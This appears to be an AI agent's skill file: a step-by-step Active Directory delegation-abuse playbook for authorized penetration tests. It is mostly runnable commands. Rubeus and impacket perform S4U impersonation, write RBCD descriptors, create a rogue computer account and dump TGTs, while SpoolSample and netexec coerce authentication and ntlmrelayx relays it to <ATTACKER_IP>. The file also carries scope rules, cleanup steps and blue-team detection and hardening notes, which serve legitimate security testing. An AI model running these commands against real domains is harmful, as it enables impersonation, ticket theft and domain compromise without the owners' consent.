---
name: ad-delegation-abuse
description: >
  Active Directory delegation abuse workflow for authorized internal assessments:
  unconstrained delegation, constrained delegation, resource-based constrained
  delegation (RBCD), S4U2Self/S4U2Proxy, msDS-AllowedToDelegateTo,
  msDS-AllowedToActOnBehalfOfOtherIdentity, MachineAccountQuota, computer
  account creation, printer/coercion links, ticket requests, cleanup, evidence,
  and defensive guidance.
  Triggers: AD delegation abuse, unconstrained delegation, constrained
  delegation, RBCD, resource-based constrained delegation, S4U2Self, S4U2Proxy,
  msDS-AllowedToDelegateTo, msDS-AllowedToActOnBehalfOfOtherIdentity, Rubeus s4u,
  getST.py, addcomputer.py, setrbcd.py, printer bug, SpoolSample, krbrelayx.
version: 1.0.0
action_class: active_attack
gate_required: soft
maturity_level: practical_v1
review_status: peer_reviewed
---
# AD Delegation Abuse

> Before concluding a path is impossible, search first: web search, writeups, PoC/exploit repos, CVE/NVD, vendor docs — and your own knowledge of the technology. Record what you searched and what you found; only then may a hypothesis be deferred or killed.

## Philosophy
Kerberos delegation abuse is an **impersonation and ticket-handling discipline**, not a generic lateral-movement shortcut. Unconstrained delegation captures forwarded TGTs; classic constrained delegation uses `msDS-AllowedToDelegateTo` and forwardable S4U; RBCD lets the target resource decide who may impersonate to it through `msDS-AllowedToActOnBehalfOfOtherIdentity`.
Operator rules:
1. **Authorized internal only.** Stay inside approved domains, hosts, identities, source systems, and time windows.
2. **Separate discovery from abuse.** Enumeration is usually safe; S4U requests, coercion, computer creation, and directory writes require explicit approval.
3. **Prefer reversible proofs.** Request one service ticket and perform one benign Kerberos access check before any code execution.
4. **Do not persist without approval.** Remove created computers, DNS records, RBCD descriptors, SPNs, delegation flags, and imported tickets.
5. **Protect tickets like credentials.** TGTs, kirbi files, ccaches, hashes, AES keys, and machine passwords are sensitive artifacts.
Use after `ad-methodology-enum`, `ad-bloodhound-attack-paths`, and `ad-acl-abuse` identify a delegation edge or writable computer object.
---
## Phase 0 — Scope, Workspace, and Guardrails
Confirm before exploitation:
- Domain FQDN, DC, target computer/service, source account, and impersonated user are in scope.
- The allowed proof is defined: read-only ticket request, share listing, WinRM check, LDAP bind, or no access proof.
- Directory writes are separately approved for RBCD, temporary SPNs, DNS records, or computer account creation.
- Ticket retention, redaction, cleanup owner, and rollback window are known.
```bash
mkdir -p ~/engagements/<CLIENT>/ad-delegation/{raw,evidence,prestate,tickets,cleanup,notes}
chmod 700 ~/engagements/<CLIENT>/ad-delegation
cd ~/engagements/<CLIENT>/ad-delegation
printf '%s\n' "domain=<DOMAIN.FQDN>" "dc=<DC_FQDN_OR_IP>" \
  "base_dn=<DC=corp,DC=local>" "operator=<DOMAIN\\USER>" \
  "date_utc=$(date -u +%FT%TZ)" | tee notes/context.txt
```
Sync time before Kerberos work:
```bash
sudo ntpdate <DC_FQDN> || sudo chronyd -q 'server <DC_FQDN> iburst'
kinit '<USER>@<DOMAIN.FQDN>' && klist | tee evidence/operator_klist.txt
```
---
## Phase 1 — Delegation Concepts and Triage
| Type | Key indicator | What you need | Abuse result | Write required? |
|---|---|---|---|---|
| Unconstrained | `TRUSTED_FOR_DELEGATION` UAC bit (`524288`) | Local admin/SYSTEM or controlled unconstrained host | Harvest inbound forwarded TGTs | No, unless creating/enabling a host |
| Classic constrained (KCD) | `msDS-AllowedToDelegateTo` | Delegating account TGT/key; often `TRUSTED_TO_AUTH_FOR_DELEGATION` | S4U to listed SPNs, often with `altservice` | No if already configured |
| Resource-based constrained (RBCD) | `msDS-AllowedToActOnBehalfOfOtherIdentity` on target | SPN-bearing account plus write rights over target computer | S4U to target as privileged user | Yes, if setting RBCD |
| Protocol transition | `S4U2Self` | Service account with SPN | TGS to self for impersonated user | No |
| S4U2Proxy | KDC checks delegation | Self TGS plus delegation authorization | TGS to backend service | No/Yes depending type |
Important constraints:
- Users marked **Account is sensitive and cannot be delegated** and members of Protected Users typically block delegation impersonation.
- KCD normally requires a forwardable S4U2Self ticket; RBCD can work with non-forwardable S4U2Self tickets.
- `altservice`/AnySPN can swap service class when the same machine account key protects multiple SPNs; request the exact SPN when possible and document swaps.
- LDAP/DC tickets can become domain-compromise proof paths; route DCSync to `ad-dcsync-replication`.
---
## Phase 2 — Enumerate Delegation State
### Windows / PowerView
```powershell
. .\PowerView.ps1
Get-DomainComputer -Unconstrained -Properties name,dnshostname,useraccountcontrol |
  Tee-Object raw\unconstrained_computers.txt
Get-DomainUser -TrustedToAuth -Properties samaccountname,serviceprincipalname,msds-allowedtodelegateto |
  Tee-Object raw\kcd_users_trustedtoauth.txt
Get-DomainComputer -TrustedToAuth -Properties samaccountname,dnshostname,msds-allowedtodelegateto |
  Tee-Object raw\kcd_computers_trustedtoauth.txt
Get-ADComputer -Filter * -Properties msDS-AllowedToActOnBehalfOfOtherIdentity |
  ? { $_.'msDS-AllowedToActOnBehalfOfOtherIdentity' } |
  Select Name,DNSHostName,DistinguishedName |
  Tee-Object raw\rbcd_targets.txt
```
### Linux / LDAP
```bash
ldapsearch -LLL -H ldap://<DC_FQDN> -D '<DOMAIN>\<USER>' -W -b '<BASE_DN>' \
  '(&(objectCategory=computer)(userAccountControl:1.2.840.113556.1.4.803:=524288))' \
  dNSHostName sAMAccountName userAccountControl | tee raw/unconstrained_ldap.ldif
ldapsearch -LLL -H ldap://<DC_FQDN> -D '<DOMAIN>\<USER>' -W -b '<BASE_DN>' \
  '(msDS-AllowedToDelegateTo=*)' sAMAccountName servicePrincipalName msDS-AllowedToDelegateTo \
  | tee raw/kcd_ldap.ldif
ldapsearch -LLL -H ldap://<DC_FQDN> -D '<DOMAIN>\<USER>' -W -b '<BASE_DN>' \
  '(msDS-AllowedToActOnBehalfOfOtherIdentity=*)' sAMAccountName dNSHostName \
  msDS-AllowedToActOnBehalfOfOtherIdentity | tee raw/rbcd_ldap.ldif
```
BloodHound queries:
```cypher
MATCH p=(a)-[:AllowedToDelegate]->(b) RETURN p LIMIT 100
MATCH p=(a)-[:AllowedToAct]->(b) RETURN p LIMIT 100
MATCH (c:Computer {unconstraineddelegation:true}) RETURN c.name,c.operatingsystem
```
Validate graph findings manually; stale `AllowedToAct` and `AllowedToDelegate` edges are common.
---
## Phase 3 — Computer Account and SPN Preconditions
RBCD usually needs an SPN-bearing principal you control. A computer account is common because it automatically has HOST/CIFS-style SPNs.
```powershell
# Domain MachineAccountQuota and existing creator metadata.
Get-DomainObject -Identity '<BASE_DN>' -Properties ms-DS-MachineAccountQuota |
  Tee-Object evidence\machine_account_quota.txt
Get-ADComputer -Filter 'ms-DS-CreatorSID -like "*"' -Properties ms-DS-CreatorSID |
  Select Name,DNSHostName,ms-DS-CreatorSID | Tee-Object raw\created_computers.txt
```
```bash
# Create only with approval; choose a unique name and strong random password.
impacket-addcomputer -computer-name 'RBCD01$' -computer-pass '<LONG_RANDOM_MACHINE_PASS>' \
  -dc-ip <DC_IP> '<DOMAIN.FQDN>/<USER>:<PASSWORD>' | tee evidence/addcomputer_rbcd01.txt
ldapsearch -LLL -H ldap://<DC_FQDN> -D '<DOMAIN>\<USER>' -W -b '<BASE_DN>' \
  '(sAMAccountName=RBCD01$)' dNSHostName servicePrincipalName objectSid | tee evidence/rbcd01_object.ldif
```
Notes:
- Default `ms-DS-MachineAccountQuota` is often `10`, but many hardened domains set it to `0`.
- Creating computer accounts generates Event 4741 and may violate change-control if not preapproved.
- If using a user/service account instead, confirm it has an SPN and known key material.
---
## Phase 4 — Unconstrained Delegation Workflow
Use when you control a host already trusted for unconstrained delegation or when enabling a lab/approved controlled host.
```powershell
# Identify sensitive users who could generate valuable TGTs but may be protected.
Get-DomainUser -Properties samaccountname,useraccountcontrol,admincount,memberof |
  ? { $_.useraccountcontrol -notmatch 'ACCOUNT_NOT_DELEGATED' -and $_.admincount -eq 1 } |
  Select samaccountname,admincount,useraccountcontrol | Tee-Object evidence\delegable_admin_candidates.txt
# On the unconstrained host, triage tickets without dumping LSASS unless approved.
.\Rubeus.exe triage | Tee-Object evidence\rubeus_triage_unconstrained.txt
.\Rubeus.exe monitor /interval:15 /nowrap /filteruser:<OPTIONAL_USER> /targetuser:<OPTIONAL_SERVICE> \
  | Tee-Object raw\rubeus_monitor.txt
```
If TGT export is approved:
```powershell
.\Rubeus.exe dump /service:krbtgt /nowrap /outfile:tickets\unconstrained_tgts.kirbi
.\Rubeus.exe ptt /ticket:tickets\<USER>_krbtgt.kirbi
klist
```
Coercion link, only when approved:
```powershell
# PrinterBug example: coerce a print server/DC to authenticate to the unconstrained host.
.\SpoolSample.exe <COERCED_SERVER_FQDN> <UNCONSTRAINED_HOST_FQDN>
```
```bash
# krbrelayx export pattern for controlled unconstrained host.
python3 krbrelayx.py -hashes :<CONTROLLED_MACHINE_NT_HASH> | tee raw/krbrelayx_unconstrained.txt
netexec smb <COERCED_SERVER> -u '<USER>' -p '<PASSWORD>' -M coerce_plus \
  -o LISTENER=<UNCONSTRAINED_HOST_FQDN> METHOD=PrinterBug | tee evidence/coerce_printerbug.txt
```
Stop at ticket proof unless the RoE explicitly allows DCSync, secretsdump, or lateral movement.
---
## Phase 5 — Classic Constrained Delegation (KCD)
Preconditions: you have the delegating account's TGT/key/password and it is allowed to delegate to the target SPN(s) in `msDS-AllowedToDelegateTo`.
```powershell
# Capture exact KCD configuration before any S4U request.
Get-ADObject -Identity '<DELEGATING_ACCOUNT_DN>' \
  -Properties samAccountName,servicePrincipalName,userAccountControl,msDS-AllowedToDelegateTo |
  Select samAccountName,servicePrincipalName,userAccountControl,msDS-AllowedToDelegateTo |
  Tee-Object prestate\kcd_delegating_account.txt
# Rubeus: S4U2Self + S4U2Proxy to listed SPN; inject only if approved.
.\Rubeus.exe s4u /user:<DELEGATING_ACCOUNT> /domain:<DOMAIN.FQDN> /aes256:<AES256_KEY> \
  /impersonateuser:<TARGET_USER> /msdsspn:"CIFS/<TARGET_HOST_FQDN>" \
  /altservice:HOST /outfile:tickets\kcd_<TARGET_USER>_host.kirbi /nowrap
.\Rubeus.exe ptt /ticket:tickets\kcd_<TARGET_USER>_host.kirbi
```
```bash
# Linux: get a TGT then perform S4U. Prefer AES where possible.
impacket-getTGT '<DOMAIN.FQDN>/<DELEGATING_ACCOUNT>' -aesKey <AES256_KEY> -dc-ip <DC_IP>
KRB5CCNAME=<DELEGATING_ACCOUNT>.ccache impacket-getST \
  -spn 'CIFS/<TARGET_HOST_FQDN>' -altservice 'HOST/<TARGET_HOST_FQDN>' \
  -impersonate '<TARGET_USER>' -k -no-pass -dc-ip <DC_IP> '<DOMAIN.FQDN>/<DELEGATING_ACCOUNT>' \
  | tee evidence/getst_kcd.txt
export KRB5CCNAME=$(pwd)/<TARGET_USER>.ccache
smbclient -k //<TARGET_HOST_FQDN>/C$ -c 'dir' | tee evidence/kcd_cifs_dir.txt
```
Do not broaden KCD by setting `TRUSTED_TO_AUTH_FOR_DELEGATION` or editing `msDS-AllowedToDelegateTo` unless the engagement explicitly allows ACL/delegation modification.
---
## Phase 6 — RBCD Setup, S4U, and Cleanup
Preconditions: you can write `msDS-AllowedToActOnBehalfOfOtherIdentity` on the target computer, and you control an SPN-bearing account.
```bash
# Preserve existing RBCD descriptor first.
impacket-rbcd -delegate-to '<TARGET_COMPUTER>$' -action read \
  -dc-ip <DC_IP> '<DOMAIN.FQDN>/<WRITER_USER>:<PASSWORD>' | tee prestate/rbcd_before.txt
# Write only your controlled principal.
impacket-rbcd -delegate-to '<TARGET_COMPUTER>$' -delegate-from 'RBCD01$' \
  -dc-ip <DC_IP> -action write '<DOMAIN.FQDN>/<WRITER_USER>:<PASSWORD>' \
  | tee evidence/rbcd_write.txt
# Request S4U2Self+S4U2Proxy ticket to target service.
impacket-getST -spn 'cifs/<TARGET_HOST_FQDN>' -impersonate '<TARGET_USER>' \
  -dc-ip <DC_IP> '<DOMAIN.FQDN>/RBCD01$:<LONG_RANDOM_MACHINE_PASS>' \
  | tee evidence/getst_rbcd.txt
export KRB5CCNAME=$(pwd)/<TARGET_USER>.ccache
smbclient -k //<TARGET_HOST_FQDN>/C$ -c 'dir' | tee evidence/rbcd_cifs_dir.txt
```
Windows equivalent:
```powershell
$Sid = (Get-DomainComputer RBCD01 -Properties objectsid).objectsid
$SD = New-Object Security.AccessControl.RawSecurityDescriptor -ArgumentList "O:BAD:(A;;CCDCLCSWRPWPDTLOCRSDRCWDWO;;;$Sid)"
$Bytes = New-Object byte[] ($SD.BinaryLength); $SD.GetBinaryForm($Bytes,0)
Get-DomainComputer '<TARGET_COMPUTER>' -Properties msDS-AllowedToActOnBehalfOfOtherIdentity |
  Tee-Object prestate\target_rbcd_before.txt
Get-DomainComputer '<TARGET_COMPUTER>' |
  Set-DomainObject -Set @{'msDS-AllowedToActOnBehalfOfOtherIdentity'=$Bytes}
.\Rubeus.exe s4u /user:RBCD01$ /aes256:<AES256_KEY> /impersonateuser:<TARGET_USER> \
  /msdsspn:cifs/<TARGET_HOST_FQDN> /ptt /nowrap
```
Cleanup:
```bash
impacket-rbcd -delegate-to '<TARGET_COMPUTER>$' -delegate-from 'RBCD01$' \
  -dc-ip <DC_IP> -action remove '<DOMAIN.FQDN>/<WRITER_USER>:<PASSWORD>' \
  | tee cleanup/rbcd_remove.txt
impacket-rbcd -delegate-to '<TARGET_COMPUTER>$' -action read \
  -dc-ip <DC_IP> '<DOMAIN.FQDN>/<WRITER_USER>:<PASSWORD>' | tee cleanup/rbcd_after.txt
```
Never use `flush` unless you own every existing entry or have explicit approval; it can remove legitimate delegation.
---
## Phase 7 — Coercion, Relay, and Delegation Chains
Delegation abuse often chains with coercion or relay, but treat this as a separate approval gate.
```bash
ntlmrelayx.py -t ldaps://<DC_FQDN> --delegate-access --escalate-user RBCD01$ \
  --no-smb2support | tee raw/ntlmrelayx_rbcd.txt
netexec smb <COERCED_HOST> -u '<USER>' -p '<PASSWORD>' -M coerce_plus \
  -o LISTENER=<ATTACKER_IP> METHOD=PrinterBug | tee evidence/coerce_to_relay.txt
```
For Kerberos relay/KrbRelayUp-style local SYSTEM paths, document same-host SPN/key assumptions and route execution to the approved lateral-movement skill. Do not use one-click wrappers in production without a rollback plan.
---
## Phase 8 — Ticket Use and Minimal Access Proof
Choose the least invasive service proof for the ticket you requested.
```bash
export KRB5CCNAME=$(pwd)/<TARGET_USER>.ccache
# CIFS listing only; avoid file writes.
smbclient -k //<TARGET_HOST_FQDN>/C$ -c 'dir' | tee evidence/cifs_ticket_proof.txt
# LDAP bind/query proof.
ldapsearch -Y GSSAPI -H ldap://<DC_FQDN> -b '<TARGET_DN>' -s base dn | tee evidence/ldap_ticket_proof.txt
```
Use WinRM/remote execution, service creation, secrets dumping, or DCSync only when the corresponding technique is explicitly approved.
---
## Phase 9 — Evidence Package and Cleanup
```bash
# Hash sensitive artifacts without printing ticket contents.
find tickets evidence prestate cleanup -type f -maxdepth 2 -print0 | xargs -0 sha256sum \
  | tee evidence/artifact_sha256s.txt
# Remove imported tickets from current session when done.
kdestroy 2>/dev/null || true
```
```markdown
### DEL-001: <TYPE> delegation allowed impersonation to <TARGET>
- Scope approval: <ticket/statement>
- Delegating principal / SID: <ACCOUNT> / <SID>
- Target service and host: <SPN> / <HOST>
- Impersonated user / action: <USER> / <S4U|RBCD write|coercion|ticket proof>
- Pre-state / proof / cleanup: prestate/<file> / evidence/<file> / cleanup/<file>
- Recommendation: remove unsafe delegation, set sensitive accounts non-delegable, restrict MAQ/coercion
```
Cleanup checklist:
- Remove RBCD entries you added and verify `msDS-AllowedToActOnBehalfOfOtherIdentity` state.
- Delete approved test computer accounts/DNS records and remove temporary SPNs, delegation flags, and staging ACL/group changes.
- Purge local kirbi/ccache files or store them encrypted; confirm no tickets remain injected in operator sessions.
## MITRE ATT&CK Mapping
- **TA0007 — Discovery**: T1087.002 Domain Account; T1069.002 Domain Groups; T1482 Domain Trust Discovery; T1615 Group Policy Discovery.
- **TA0004 — Privilege Escalation**: T1098 Account Manipulation for RBCD/computer/SPN changes; T1134 Access Token Manipulation analog via impersonation context.
- **TA0008 — Lateral Movement**: T1550.003 Pass the Ticket; T1021.002 SMB/Windows Admin Shares; T1021.006 WinRM when approved.
- **TA0006 — Credential Access**: T1558 Steal or Forge Kerberos Tickets; DCSync follow-on maps to T1003.006 when explicitly authorized.
- **TA0003 — Persistence** *(avoid unless explicitly approved)*: T1098 Account Manipulation through durable delegation attributes or rogue computers.
## Pitfalls
- Confusing classic constrained delegation with RBCD and misreading which object stores the authorization.
- Forgetting that RBCD writes the target computer's `msDS-AllowedToActOnBehalfOfOtherIdentity`, not the delegating account.
- Assuming `MachineAccountQuota > 0` authorizes creating production computer objects.
- Requesting RC4-only tickets in AES-only domains; prefer AES keys when available.
- Missing `Account is sensitive and cannot be delegated` or Protected Users restrictions.
- Using `altservice` without documenting the original SPN and service-class swap.
- Overwriting or flushing legitimate RBCD descriptors during cleanup.
- Treating PrinterBug/coercion as low risk or running DCSync/secretsdump without separate approval.
- Leaving kirbi/ccache files, machine passwords, DNS records, or created computers behind.
## OPSEC Notes
- Delegation enumeration is LDAP-visible; broad scans and BloodHound collection may stand out.
- S4U requests and service-ticket use generate Kerberos telemetry such as 4769 and KDC service patterns.
- Computer creation and changes to delegation attributes commonly generate 4741, 4742, 4738, 5136, and replication metadata.
- Rubeus, Mimikatz, Impacket, krbrelayx, ntlmrelayx, SpoolSample, and NetExec modules are widely detected; coordinate rather than bypass controls.
- Coercion can trigger network IDS, print spooler/EFSRPC/DFS events, and unexpected inbound authentications.
- Store tickets, hashes, AES keys, ccaches, PFX files, and machine passwords in encrypted evidence locations.
## Detection Note (Blue Team)
Defenders can detect this workflow by correlating delegation attribute enumeration, `TRUSTED_FOR_DELEGATION` and `TRUSTED_TO_AUTH_FOR_DELEGATION` changes, `msDS-AllowedToDelegateTo` changes, `msDS-AllowedToActOnBehalfOfOtherIdentity` writes, new computer accounts, unusual DNS records, coercion attempts, and S4U-heavy 4769 patterns from non-standard hosts.
Hardening priorities: remove unconstrained delegation except where unavoidable, set privileged users to **Account is sensitive and cannot be delegated**, use Protected Users for Tier-0 accounts, restrict `SeEnableDelegationPrivilege`, set `ms-DS-MachineAccountQuota=0` where feasible, require LDAPS/signing/channel binding, disable Print Spooler and unnecessary coercion surfaces on DCs, review BloodHound `AllowedToDelegate`/`AllowedToAct` edges, and alert on delegation descriptor changes.
